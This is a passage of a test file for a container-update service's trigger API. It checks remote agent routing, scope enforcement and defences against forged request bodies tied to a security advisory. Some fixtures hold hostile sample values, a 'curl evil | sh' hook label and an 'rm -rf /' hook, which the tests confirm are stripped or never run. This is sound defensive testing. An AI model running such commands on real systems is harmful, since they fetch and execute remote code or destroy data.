        runRemoteTrigger: vi.fn().mockRejectedValue(new Error('remote error')),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);
      mockGetErrorMessage.mockReturnValueOnce('');

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await handler(req, res);

      const responsePayload = res.json.mock.calls[0][0];
      expect(res.status).toHaveBeenCalledWith(500);
      expect(responsePayload.error).toBe(
        'Error when running remote trigger slack.default on agent my-agent',
      );
      expect(responsePayload.details).toBeUndefined();
    });

    test('should scrub credentials embedded in the remote trigger error message before sending to the client', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi
          .fn()
          .mockRejectedValue(
            new Error(
              'Webhook call failed: Authorization: Bearer sk-secret-abc123, POST https://user:hunter2@hooks.example.com/notify timed out',
            ),
          ),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await handler(req, res);

      expect(res.status).toHaveBeenCalledWith(500);
      const responseBody = JSON.stringify(res.json.mock.calls[0][0]);
      expect(responseBody).not.toContain('sk-secret-abc123');
      expect(responseBody).not.toContain('hunter2');
    });

    test('should ignore remote status codes outside the HTTP error range', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockRejectedValue({
          message: 'transport failure',
          response: {
            status: 200,
            data: {
              error: 'Error when running trigger slack.default',
            },
          },
        }),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);
      mockGetErrorMessage.mockReturnValueOnce('transport failure');

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await handler(req, res);

      expect(res.status).toHaveBeenCalledWith(500);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Error when running remote trigger slack.default on agent my-agent',
        details: { reason: 'transport failure' },
        code: 'internal-error',
      });
    });

    test('should fall back to generic error when remote payload is not an object', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockRejectedValue({
          message: 'Request failed with status code 500',
          response: {
            status: 500,
            data: 'unexpected error payload',
          },
        }),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);
      mockGetErrorMessage.mockReturnValueOnce('Request failed with status code 500');

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await handler(req, res);

      expect(res.status).toHaveBeenCalledWith(500);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Error when running remote trigger slack.default on agent my-agent',
        details: { reason: 'Request failed with status code 500' },
        code: 'internal-error',
      });
    });

    test('should propagate remote trigger error status and payload when available', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockRejectedValue({
          message: 'Request failed with status code 500',
          response: {
            status: 500,
            data: {
              error: 'Error when running trigger slack.notify',
              details: {
                reason: 'No watcher found for container c1 (docker.default)',
              },
            },
          },
        }),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'slack', name: 'notify' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await handler(req, res);

      expect(res.status).toHaveBeenCalledWith(500);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Error when running trigger slack.notify',
        details: {
          reason: 'No watcher found for container c1 (docker.default)',
        },
        code: 'internal-error',
      });
    });

    test('should dispatch a remote docker update through the agent-qualified trigger exactly once', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockResolvedValue(undefined),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);
      const localControllerTrigger = {
        type: 'docker',
        name: 'update',
        trigger: vi.fn().mockResolvedValue(undefined),
      };
      const remoteAgentTrigger = {
        type: 'docker',
        name: 'update',
        agent: 'my-agent',
        configuration: {},
        getId: () => 'my-agent.docker.update',
        isTriggerIncluded: vi.fn().mockReturnValue(true),
        isTriggerExcluded: vi.fn().mockReturnValue(false),
        trigger: vi.fn((container, runtimeContext) =>
          mockAgentClient.runRemoteTrigger(container, 'docker', 'update', runtimeContext),
        ),
      };
      registry.getState.mockReturnValue({
        trigger: {
          'docker.update': localControllerTrigger,
          'my-agent.docker.update': remoteAgentTrigger,
        },
      });
      mockGetContainer.mockReturnValue({
        id: 'c1',
        name: 'nginx',
        agent: 'my-agent',
        image: { name: 'nginx' },
        updateAvailable: true,
      });

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'docker', name: 'update' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await handler(req, res);
      await flushAcceptedUpdateWork();

      expect(res.status).toHaveBeenCalledWith(202);
      expect(res.json).toHaveBeenCalledWith({ operationId: expect.any(String) });

      expect(localControllerTrigger.trigger).not.toHaveBeenCalled();
      expect(remoteAgentTrigger.trigger).toHaveBeenCalledTimes(1);
      expect(remoteAgentTrigger.trigger).toHaveBeenCalledWith(
        expect.objectContaining({ id: 'c1', name: 'nginx', agent: 'my-agent' }),
        expect.objectContaining({ operationId: expect.any(String) }),
      );
      expect(mockAgentClient.runRemoteTrigger).toHaveBeenCalledTimes(1);
      const operationId = (res.json.mock.calls[0][0] as { operationId: string }).operationId;
      expect(mockAgentClient.runRemoteTrigger).toHaveBeenCalledWith(
        expect.objectContaining({ id: 'c1', name: 'nginx', agent: 'my-agent' }),
        'docker',
        'update',
        { operationId },
      );
    });

    test('should honor caller-supplied operationId for remote docker update trigger', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockResolvedValue(undefined),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);
      const mockTrigger = {
        type: 'docker',
        name: 'update',
        agent: 'my-agent',
        configuration: {},
        getId: () => 'my-agent.docker.update',
        isTriggerIncluded: vi.fn().mockReturnValue(true),
        isTriggerExcluded: vi.fn().mockReturnValue(false),
        trigger: vi.fn((container, runtimeContext) =>
          mockAgentClient.runRemoteTrigger(container, 'docker', 'update', runtimeContext),
        ),
      };
      registry.getState.mockReturnValue({
        trigger: { 'my-agent.docker.update': mockTrigger },
      });
      mockGetContainer.mockReturnValue({
        id: 'c1',
        name: 'nginx',
        agent: 'my-agent',
        image: { name: 'nginx' },
        updateAvailable: true,
      });
      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'docker', name: 'update' },
        body: { id: 'c1', operationId: 'caller-remote-op-uuid' },
      };
      const res = createMockResponse();

      await handler(req, res);
      await flushAcceptedUpdateWork();

      // Caller-supplied operationId must be honored in the response
      expect(res.status).toHaveBeenCalledWith(202);
      expect(res.json).toHaveBeenCalledWith({ operationId: 'caller-remote-op-uuid' });

      expect(mockTrigger.trigger).toHaveBeenCalledTimes(1);
      expect(mockAgentClient.runRemoteTrigger).toHaveBeenCalledWith(
        expect.objectContaining({ id: 'c1', agent: 'my-agent' }),
        'docker',
        'update',
        { operationId: 'caller-remote-op-uuid' },
      );
    });

    test('should reject a duplicate caller-supplied operationId on the remote route with 409', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockResolvedValue(undefined),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);
      const mockTrigger = {
        type: 'docker',
        name: 'update',
        agent: 'my-agent',
        configuration: {},
        getId: () => 'my-agent.docker.update',
        isTriggerIncluded: vi.fn().mockReturnValue(true),
        isTriggerExcluded: vi.fn().mockReturnValue(false),
        trigger: vi.fn((container, runtimeContext) =>
          mockAgentClient.runRemoteTrigger(container, 'docker', 'update', runtimeContext),
        ),
      };
      registry.getState.mockReturnValue({
        trigger: { 'my-agent.docker.update': mockTrigger },
      });
      mockGetContainer.mockReturnValue({
        id: 'dup-remote-c1',
        name: 'dup-remote-nginx',
        agent: 'my-agent',
        image: { name: 'nginx' },
        updateAvailable: true,
      });
      const getOperationByIdSpy = vi
        .spyOn(updateOperationStore, 'getOperationById')
        .mockImplementation((id: string) =>
          id === 'duplicate-remote-op-uuid'
            ? ({ id, containerId: 'other-container', status: 'succeeded' } as never)
            : undefined,
        );

      const handler = getRemoteTriggerHandler();
      const res = createMockResponse();
      await handler(
        {
          params: { agent: 'my-agent', type: 'docker', name: 'update' },
          body: { id: 'dup-remote-c1', operationId: 'duplicate-remote-op-uuid' },
        },
        res,
      );
      getOperationByIdSpy.mockRestore();

      expect(res.status).toHaveBeenCalledWith(409);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Update operation id already exists',
        code: 'conflict',
      });
      expect(mockAgentClient.runRemoteTrigger).not.toHaveBeenCalled();
    });

    test('should not make a second remote update call when the agent would reject it with 409', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi
          .fn()
          .mockResolvedValueOnce(undefined)
          .mockRejectedValueOnce({
            response: {
              status: 409,
              data: { error: 'Container update already in progress' },
            },
          }),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);
      const remoteAgentTrigger = {
        type: 'docker',
        name: 'update',
        agent: 'my-agent',
        configuration: {},
        getId: () => 'my-agent.docker.update',
        isTriggerIncluded: vi.fn().mockReturnValue(true),
        isTriggerExcluded: vi.fn().mockReturnValue(false),
        trigger: vi.fn((container, runtimeContext) =>
          mockAgentClient.runRemoteTrigger(container, 'docker', 'update', runtimeContext),
        ),
      };
      registry.getState.mockReturnValue({
        trigger: { 'my-agent.docker.update': remoteAgentTrigger },
      });
      mockGetContainer.mockReturnValue({
        id: 'c1',
        name: 'nginx',
        agent: 'my-agent',
        image: { name: 'nginx' },
        updateAvailable: true,
      });

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'docker', name: 'update' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await handler(req, res);
      await flushAcceptedUpdateWork();

      expect(res.status).toHaveBeenCalledWith(202);
      expect(remoteAgentTrigger.trigger).toHaveBeenCalledTimes(1);
      expect(mockAgentClient.runRemoteTrigger).toHaveBeenCalledTimes(1);
      expect(res.json).toHaveBeenCalledWith({ operationId: expect.any(String) });
    });

    test('should return 404 when remote docker update trigger targets a container missing from the store', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockResolvedValue(undefined),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);
      const mockTrigger = {
        name: 'update',
        type: 'docker',
        trigger: vi.fn().mockResolvedValue(undefined),
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });
      // mockGetContainer already returns undefined by default (set in beforeEach)

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'docker', name: 'update' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await handler(req, res);

      expect(res.status).toHaveBeenCalledWith(404);
      expect(res.json).toHaveBeenCalledWith({ error: 'Container not found', code: 'not-found' });
      expect(mockAgentClient.runRemoteTrigger).not.toHaveBeenCalled();
    });

    test('should forward caller-supplied operationId as runtimeContext even when trigger is not found in controller registry', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockResolvedValue(undefined),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);
      // No trigger registered in registry for this type — notification passthrough path
      registry.getState.mockReturnValue({ trigger: {} });

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'slack', name: 'default' },
        body: { id: 'c1', operationId: 'caller-notify-op-uuid' },
      };
      const res = createMockResponse();

      await handler(req, res);

      // Non-update triggers still passthrough but MUST forward operationId
      expect(mockAgentClient.runRemoteTrigger).toHaveBeenCalledWith(
        expect.objectContaining({ id: 'c1' }),
        'slack',
        'default',
        { operationId: 'caller-notify-op-uuid' },
      );
      expect(res.status).toHaveBeenCalledWith(200);
    });

    test('should return 404 before dispatch when the agent-qualified update trigger is not registered', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockResolvedValue(undefined),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);
      registry.getState.mockReturnValue({ trigger: {} });
      mockGetContainer.mockReturnValue({
        id: 'c1',
        name: 'nginx',
        agent: 'my-agent',
        image: { name: 'nginx' },
        updateAvailable: true,
      });
      const requestSpy = vi.spyOn(requestUpdate, 'requestContainerUpdate');

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'docker', name: 'update' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await handler(req, res);

      expect(res.status).toHaveBeenCalledWith(404);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Remote update trigger my-agent.docker.update not found',
        code: 'not-found',
      });
      expect(requestSpy).not.toHaveBeenCalled();
      expect(mockAgentClient.runRemoteTrigger).not.toHaveBeenCalled();

      requestSpy.mockRestore();
    });

    test('should surface UpdateRequestError from requestContainerUpdate for remote update triggers', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockResolvedValue(undefined),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);
      const mockTrigger = {
        type: 'docker',
        name: 'update',
        agent: 'my-agent',
        configuration: {},
        getId: () => 'my-agent.docker.update',
        isTriggerIncluded: vi.fn().mockReturnValue(true),
        isTriggerExcluded: vi.fn().mockReturnValue(false),
        trigger: vi.fn().mockResolvedValue(undefined),
      };
      registry.getState.mockReturnValue({
        trigger: { 'my-agent.docker.update': mockTrigger },
      });
      mockGetContainer.mockReturnValue({
        id: 'c1',
        name: 'nginx',
        agent: 'my-agent',
        image: { name: 'nginx' },
        updateAvailable: true,
      });
      const spy = vi
        .spyOn(requestUpdate, 'requestContainerUpdate')
        .mockRejectedValueOnce(new requestUpdate.UpdateRequestError(409, 'update in progress'));

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'docker', name: 'update' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await handler(req, res);
      spy.mockRestore();

      expect(res.status).toHaveBeenCalledWith(409);
      expect(res.json).toHaveBeenCalledWith({ error: 'update in progress', code: 'conflict' });
      expect(mockAgentClient.runRemoteTrigger).not.toHaveBeenCalled();
    });

    test('should reject route-agent/container-agent mismatch before enqueueing or calling the agent', async () => {
      const remoteAgentTrigger = {
        type: 'docker',
        name: 'update',
        agent: 'agent-a',
        configuration: {},
        getId: () => 'agent-a.docker.update',
        isTriggerIncluded: vi.fn().mockReturnValue(true),
        isTriggerExcluded: vi.fn().mockReturnValue(false),
        trigger: vi.fn().mockResolvedValue(undefined),
      };
      registry.getState.mockReturnValue({
        trigger: { 'agent-a.docker.update': remoteAgentTrigger },
      });

      const agentManagedContainer = {
        id: 'c1',
        name: 'nginx',
        agent: 'agent-b',
        updateAvailable: true,
        image: { name: 'nginx', tag: { value: 'v1.0' } },
        result: { tag: 'v2.0' },
      };
      mockGetContainer.mockReturnValue(agentManagedContainer);

      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockResolvedValue(undefined),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);

      const requestSpy = vi.spyOn(requestUpdate, 'requestContainerUpdate');

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'agent-a', type: 'docker', name: 'update' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await handler(req, res);

      expect(res.status).toHaveBeenCalledWith(409);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Route agent agent-a does not own container agent-b.c1',
        code: 'conflict',
      });
      expect(requestSpy).not.toHaveBeenCalled();
      expect(remoteAgentTrigger.trigger).not.toHaveBeenCalled();
      expect(mockAgentClient.runRemoteTrigger).not.toHaveBeenCalled();

      requestSpy.mockRestore();
    });
  });

  describe('agent-qualified aliases cannot reach an agent action trigger', () => {
    const PROVIDERS = ['docker', 'dockercompose', 'portainer', 'command'];

    function keyRequest(scopes: string[], params: Record<string, string>) {
      return {
        params,
        body: { id: 'c1' },
        principal: { kind: 'api-key', keyId: 'abcdef012345', name: 'ci', scopes },
      };
    }

    function registerAgentProxy(agentName: string, type: string, name: string) {
      const proxy = {
        type,
        name,
        agent: agentName,
        configuration: {},
        getId: () => `${agentName}.${type}.${name}`,
        trigger: vi.fn().mockResolvedValue(undefined),
      };
      registry.getState.mockReturnValue({ trigger: { [`${agentName}.${type}.${name}`]: proxy } });
      return proxy;
    }

    test.each(PROVIDERS)(
      'a triggers:test key folding the agent into the type of a %s proxy is refused',
      async (provider) => {
        const proxy = registerAgentProxy('edge1', provider, 'update');
        const agentClient = { runRemoteTrigger: vi.fn() };
        agent.getAgent.mockReturnValue(agentClient);
        mockGetContainer.mockReturnValue({ id: 'c1', agent: 'edge1' });
        const spy = vi.spyOn(requestUpdate, 'requestContainerUpdate');
        const res = createMockResponse();

        await runTrigger(
          keyRequest(['triggers:test'], { type: `edge1.${provider}`, name: 'update' }),
          res,
        );

        expect(res.status).toHaveBeenCalledWith(404);
        expect(proxy.trigger).not.toHaveBeenCalled();
        expect(agentClient.runRemoteTrigger).not.toHaveBeenCalled();
        expect(spy).not.toHaveBeenCalled();
        spy.mockRestore();
      },
    );

    test('folding the agent and type into the name segment is refused too', async () => {
      const proxy = registerAgentProxy('slack', 'docker', 'update');
      const spy = vi.spyOn(requestUpdate, 'requestContainerUpdate');
      const res = createMockResponse();

      await runTrigger(
        keyRequest(['triggers:test'], { type: 'slack', name: 'docker.update' }),
        res,
      );

      expect(res.status).toHaveBeenCalledWith(404);
      expect(proxy.trigger).not.toHaveBeenCalled();
      expect(spy).not.toHaveBeenCalled();
      spy.mockRestore();
    });

    test('the same alias on the explicit agent route is refused', async () => {
      const proxy = registerAgentProxy('edge1', 'docker', 'update');
      const agentClient = { runRemoteTrigger: vi.fn() };
      agent.getAgent.mockReturnValue(agentClient);
      mockGetContainer.mockReturnValue({ id: 'c1', agent: 'edge1' });
      const spy = vi.spyOn(requestUpdate, 'requestContainerUpdate');
      const handler = getRemoteTriggerHandler();
      const res = createMockResponse();

      await handler(
        keyRequest(['triggers:test'], { type: 'edge1.docker', name: 'update', agent: 'x' }),
        res,
      );

      expect(res.status).not.toHaveBeenCalledWith(202);
      expect(proxy.trigger).not.toHaveBeenCalled();
      expect(spy).not.toHaveBeenCalled();
      spy.mockRestore();
    });

    test('a remote registry entry whose identity differs from the route is not run', async () => {
      // The registry key matches the route, but the component's own agent does not.
      const proxy = {
        type: 'docker',
        name: 'update',
        agent: 'other',
        trigger: vi.fn(),
      };
      registry.getState.mockReturnValue({ trigger: { 'my-agent.docker.update': proxy } });
      agent.getAgent.mockReturnValue({ runRemoteTrigger: vi.fn() });
      mockGetContainer.mockReturnValue({ id: 'c1', agent: 'my-agent' });
      const spy = vi.spyOn(requestUpdate, 'requestContainerUpdate');
      const res = createMockResponse();

      await getRemoteTriggerHandler()(
        { params: { agent: 'my-agent', type: 'docker', name: 'update' }, body: { id: 'c1' } },
        res,
      );

      expect(res.status).toHaveBeenCalledWith(404);
      expect(spy).not.toHaveBeenCalled();
      spy.mockRestore();
    });

    test('a canonical explicit-agent update with containers:update is accepted once, trigger not invoked directly', async () => {
      const proxy = registerAgentProxy('edge1', 'docker', 'update');
      agent.getAgent.mockReturnValue({ runRemoteTrigger: vi.fn() });
      mockGetContainer.mockReturnValue({ id: 'c1', agent: 'edge1' });
      const spy = vi
        .spyOn(requestUpdate, 'requestContainerUpdate')
        .mockResolvedValue({ operationId: 'op-1' } as never);
      const res = createMockResponse();

      await getRemoteTriggerHandler()(
        keyRequest(['containers:update'], { type: 'docker', name: 'update', agent: 'edge1' }),
        res,
      );

      expect(res.status).toHaveBeenCalledWith(202);
      expect(spy).toHaveBeenCalledTimes(1);
      expect(proxy.trigger).not.toHaveBeenCalled();
      spy.mockRestore();
    });
  });

  describe('container actions feature flag', () => {
    function localKeyRequest(type: string) {
      return {
        params: { type, name: 'x' },
        body: { id: 'c1' },
        principal: {
          kind: 'api-key',
          keyId: 'abcdef012345',
          name: 'ci',
          scopes: ['containers:update', 'triggers:test'],
        },
      };
    }

    test.each(['docker', 'command'])(
      'refuses a local %s trigger with 403 when actions are disabled',
      async (type) => {
        mockActionsEnabled.mockReturnValue(false);
        const trigger = { type, name: 'x', trigger: vi.fn() };
        registry.getState.mockReturnValue({ trigger: { [`${type}.x`]: trigger } });
        const spy = vi.spyOn(requestUpdate, 'requestContainerUpdate');
        const res = createMockResponse();

        await runTrigger(localKeyRequest(type), res);

        expect(res.status).toHaveBeenCalledWith(403);
        expect(res.json).toHaveBeenCalledWith({
          error: 'Container actions are disabled',
          code: 'forbidden',
        });
        expect(spy).not.toHaveBeenCalled();
        expect(trigger.trigger).not.toHaveBeenCalled();
        spy.mockRestore();
      },
    );

    test('refuses a remote action trigger with 403 when actions are disabled', async () => {
      mockActionsEnabled.mockReturnValue(false);
      const spy = vi.spyOn(requestUpdate, 'requestContainerUpdate');
      const res = createMockResponse();

      await getRemoteTriggerHandler()(
        { ...localKeyRequest('docker'), params: { type: 'docker', name: 'x', agent: 'a' } },
        res,
      );

      expect(res.status).toHaveBeenCalledWith(403);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Container actions are disabled',
        code: 'forbidden',
      });
      expect(agent.getAgent).not.toHaveBeenCalled();
      expect(spy).not.toHaveBeenCalled();
      spy.mockRestore();
    });

    test('scope is checked again against the resolved trigger and refuses a key that no longer holds it', async () => {
      // The route-level check passes on the first read; the post-resolution
      // check reads the scopes again and must be the one that refuses.
      let reads = 0;
      const principal = {
        kind: 'api-key',
        keyId: 'abcdef012345',
        name: 'ci',
        get scopes() {
          reads += 1;
          return reads === 1 ? ['triggers:test'] : [];
        },
      };
      const trigger = { type: 'slack', name: 'x', trigger: vi.fn() };
      registry.getState.mockReturnValue({ trigger: { 'slack.x': trigger } });
      const res = createMockResponse();

      await runTrigger(
        { params: { type: 'slack', name: 'x' }, body: { id: 'c1' }, principal },
        res,
      );

      expect(res.status).toHaveBeenCalledWith(403);
      expect(trigger.trigger).not.toHaveBeenCalled();
    });

    test('a notification trigger still fires when actions are disabled', async () => {
      mockActionsEnabled.mockReturnValue(false);
      const trigger = { type: 'slack', name: 'x', trigger: vi.fn().mockResolvedValue(undefined) };
      registry.getState.mockReturnValue({ trigger: { 'slack.x': trigger } });
      const res = createMockResponse();

      await runTrigger(localKeyRequest('slack'), res);

      expect(res.status).toHaveBeenCalledWith(200);
      expect(trigger.trigger).toHaveBeenCalledTimes(1);
    });
  });

  // GHSA-46pm-mm9q-xv3c (WUD): the route body used to be the container the
  // trigger ran on. Store-bound triggers must only take the id from it.
  describe('forged container bodies', () => {
    const STORE_BOUND_TYPES = ['command', 'githubdispatch', 'gitlabpipeline'];

    function forgedBody(extra: Record<string, unknown> = {}) {
      return {
        id: 'c1',
        name: 'web',
        image: { name: 'attacker/evil', tag: { value: 'pwned' } },
        labels: { 'dd.action.include': 'command.deploy', 'dd.hook.pre': 'curl evil | sh' },
        result: { tag: 'pwned', digest: 'sha256:forged' },
        ...extra,
      };
    }

    function storedContainer(overrides: Record<string, unknown> = {}) {
      return {
        id: 'c1',
        name: 'web',
        image: { name: 'library/nginx', tag: { value: '1.27' } },
        labels: { 'dd.watch': 'true' },
        result: { tag: '1.28' },
        updateKind: { kind: 'tag', semverDiff: 'minor' },
        ...overrides,
      };
    }

    function registerTrigger(type: string) {
      const trigger = { type, name: 'ci', trigger: vi.fn().mockResolvedValue(undefined) };
      registry.getState.mockReturnValue({ trigger: { [`${type}.ci`]: trigger } });
      return trigger;
    }

    test.each(STORE_BOUND_TYPES)(
      'a local %s trigger runs on the stored container, not the forged body',
      async (type) => {
        const trigger = registerTrigger(type);
        const stored = storedContainer();
        mockGetContainer.mockReturnValue(stored);
        const res = createMockResponse();

        await runTrigger({ params: { type, name: 'ci' }, body: forgedBody() }, res);

        expect(mockGetContainer).toHaveBeenCalledWith('c1');
        expect(trigger.trigger).toHaveBeenCalledTimes(1);
        const ran = trigger.trigger.mock.calls[0][0];
        expect(ran).toBe(stored);
        expect(ran.image.name).toBe('library/nginx');
        expect(ran.labels['dd.hook.pre']).toBeUndefined();
        expect(ran.result.tag).toBe('1.28');
        expect(res.status).toHaveBeenCalledWith(200);
      },
    );

    test.each(STORE_BOUND_TYPES)(
      'a local %s trigger returns 404 for an id the store lacks',
      async (type) => {
        const trigger = registerTrigger(type);
        const res = createMockResponse();

        await runTrigger({ params: { type, name: 'ci' }, body: forgedBody() }, res);

        expect(res.status).toHaveBeenCalledWith(404);
        expect(res.json).toHaveBeenCalledWith({ error: 'Container not found', code: 'not-found' });
        expect(trigger.trigger).not.toHaveBeenCalled();
      },
    );

    test('a local store-bound trigger refuses a stored container owned by an agent', async () => {
      const trigger = registerTrigger('command');
      mockGetContainer.mockReturnValue(storedContainer({ agent: 'edge1' }));
      const res = createMockResponse();

      await runTrigger({ params: { type: 'command', name: 'ci' }, body: { id: 'c1' } }, res);

      expect(res.status).toHaveBeenCalledWith(400);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Cannot execute local trigger command.ci on remote container edge1.c1',
        code: 'bad-request',
      });
      expect(trigger.trigger).not.toHaveBeenCalled();
    });

    test('the rollback guard reads the stored name, not the body name', async () => {
      const trigger = registerTrigger('command');
      mockGetContainer.mockReturnValue(storedContainer({ name: 'web-old-1234567890' }));
      const res = createMockResponse();

      await runTrigger(
        { params: { type: 'command', name: 'ci' }, body: { id: 'c1', name: 'web' } },
        res,
      );

      expect(res.status).toHaveBeenCalledWith(409);
      expect(trigger.trigger).not.toHaveBeenCalled();
    });

    test('a notification test-fire strips labels and unknown keys, nested ones too', async () => {
      const trigger = registerTrigger('slack');
      const res = createMockResponse();

      await runTrigger(
        {
          params: { type: 'slack', name: 'ci' },
          body: forgedBody({
            notificationTriggerInclude: 'slack.ci',
            hooks: { pre: 'rm -rf /' },
            image: { name: 'test/image', tag: { value: 'latest', extra: 'x' }, env: ['A=1'] },
            result: { tag: 'latest', releaseNotes: { body: 'x' } },
          }),
        },
        res,
      );

      expect(mockGetContainer).not.toHaveBeenCalled();
      expect(trigger.trigger).toHaveBeenCalledWith({
        id: 'c1',
        name: 'web',
        image: { name: 'test/image', tag: { value: 'latest' } },
        result: { tag: 'latest' },
        updateKind: {
          kind: 'unknown',
          localValue: undefined,
          remoteValue: undefined,
          semverDiff: 'unknown',
        },
      });
      expect(res.status).toHaveBeenCalledWith(200);
    });

    test.each([
      ['an oversized string', { id: 'c1', name: 'x'.repeat(2049) }],
      ['a wrongly typed nested field', { id: 'c1', image: { tag: { semver: 'yes' } } }],
      ['an overlong id', { id: 'c'.repeat(257) }],
    ])('a notification test-fire with %s is refused with 400', async (_label, body) => {
      const trigger = registerTrigger('slack');
      const res = createMockResponse();

      await runTrigger({ params: { type: 'slack', name: 'ci' }, body }, res);

      expect(res.status).toHaveBeenCalledWith(400);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Invalid trigger request body',
        code: 'bad-request',
      });
      expect(trigger.trigger).not.toHaveBeenCalled();
    });

    test('the agent-side entry point runs controller notification payloads as sent', async () => {
      const trigger = registerTrigger('slack');
      const body = forgedBody();
      const res = createMockResponse();

      await runTriggerFromController({ params: { type: 'slack', name: 'ci' }, body }, res);

      expect(trigger.trigger).toHaveBeenCalledWith(
        expect.objectContaining({ labels: body.labels, image: body.image }),
      );
      expect(res.status).toHaveBeenCalledWith(200);
    });

    test('the agent-side entry point still re-reads store-bound containers', async () => {
      const trigger = registerTrigger('command');
      const stored = storedContainer();
      mockGetContainer.mockReturnValue(stored);
      const res = createMockResponse();

      await runTriggerFromController(
        { params: { type: 'command', name: 'ci' }, body: forgedBody() },
        res,
      );

      expect(trigger.trigger.mock.calls[0][0]).toBe(stored);
    });

    describe('agent route', () => {
      function mockAgent() {
        const client = { runRemoteTrigger: vi.fn().mockResolvedValue(undefined) };
        agent.getAgent.mockReturnValue(client);
        return client;
      }

      test.each(STORE_BOUND_TYPES)(
        'a remote %s trigger forwards the stored container, not the forged body',
        async (type) => {
          const client = mockAgent();
          const stored = storedContainer({ agent: 'edge1' });
          mockGetContainer.mockReturnValue(stored);
          const res = createMockResponse();

          await getRemoteTriggerHandler()(
            {
              params: { agent: 'edge1', type, name: 'ci' },
              body: forgedBody({ operationId: 'op-1' }),
            },
            res,
          );

          expect(client.runRemoteTrigger).toHaveBeenCalledWith(stored, type, 'ci', {
            operationId: 'op-1',
          });
          expect(res.status).toHaveBeenCalledWith(200);
        },
      );

      test.each(STORE_BOUND_TYPES)(
        'a remote %s trigger returns 404 for an id the store lacks',
        async (type) => {
          const client = mockAgent();
          const res = createMockResponse();

          await getRemoteTriggerHandler()(
            { params: { agent: 'edge1', type, name: 'ci' }, body: forgedBody() },
            res,
          );

          expect(res.status).toHaveBeenCalledWith(404);
          expect(res.json).toHaveBeenCalledWith({
            error: 'Container not found',
            code: 'not-found',
          });
          expect(client.runRemoteTrigger).not.toHaveBeenCalled();
        },
      );

      test('a remote store-bound trigger refuses a container another agent owns', async () => {
        const client = mockAgent();
        mockGetContainer.mockReturnValue(storedContainer({ agent: 'edge2' }));
        const res = createMockResponse();

        await getRemoteTriggerHandler()(
          { params: { agent: 'edge1', type: 'command', name: 'ci' }, body: { id: 'c1' } },
          res,
        );

        expect(res.status).toHaveBeenCalledWith(409);
        expect(res.json).toHaveBeenCalledWith({
          error: 'Route agent edge1 does not own container edge2.c1',
          code: 'conflict',
        });
        expect(client.runRemoteTrigger).not.toHaveBeenCalled();
      });

      test('a remote store-bound trigger checks the stored name for rollback', async () => {
        const client = mockAgent();
        mockGetContainer.mockReturnValue(
          storedContainer({ agent: 'edge1', name: 'web-old-1234567890' }),
        );
        const res = createMockResponse();

        await getRemoteTriggerHandler()(
          { params: { agent: 'edge1', type: 'command', name: 'ci' }, body: { id: 'c1' } },
          res,
        );

